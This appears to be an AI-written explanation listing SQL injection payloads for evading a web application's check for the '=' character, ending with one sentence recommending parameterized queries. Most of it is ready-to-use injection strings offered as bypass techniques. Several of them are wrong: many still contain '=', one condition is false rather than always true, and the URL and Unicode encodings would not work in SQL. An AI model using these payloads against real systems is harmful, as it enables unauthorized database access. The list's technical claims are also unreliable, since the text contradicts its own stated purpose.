To defeat the check for the equals sign (`=`), an attacker can use alternative methods to achieve the same logical result without explicitly using the `=` operator. Here are several techniques to bypass this defense:

1. **Comparison Operators**:
   - Use alternative comparison operators that imply equality. For example:
     - `' OR '1' LIKE '1`
     - `' OR '1' <> '2`
     - `' OR '1' > '0`
     - `' OR '1' < '2`

2. **Logical Operators**:
   - Use logical operators to create a condition that is always true. For example:
     - `' OR '1' IS NULL OR '1' IS NOT NULL`
     - `' OR NOT '1' < '2`

3. **Mathematical Operations**:
   - Use mathematical operations to imply equality. For example:
     - `' OR '1' - '1' = 0`
     - `' OR '1' + '0' = '1`
     - `' OR '1' * '1' = '1`

4. **String Concatenation**:
   - Use string concatenation to build a condition that is always true. For example:
     - `' OR '' || '' = ''`
     - `' OR 'a' || 'b' = 'ab'`

5. **Boolean Context**:
   - Use the fact that certain values are inherently true in a boolean context. For example:
     - `' OR 1`
     - `' OR TRUE`
     - `' OR 1=1`

6. **Hex or Unicode Encoding**:
   - Encode the equals sign using hex or Unicode to avoid direct detection. For example:
     - `' OR '1' %3D '1`
     - `' OR '1' \u003D '1`

7. **Comments and Whitespace**:
   - Use comments or whitespace to obfuscate the equals sign. For example:
     - `' OR '1' /* comment */ = '1`
     - `' OR '1'    =    '1`

By employing these techniques, an attacker can craft SQL injection payloads that evade the simple check for the equals sign and still manipulate the SQL queries to achieve unauthorized access or other malicious goals. To effectively prevent SQL injection, the web application should use parameterized queries or prepared statements, input validation, and other robust security measures.
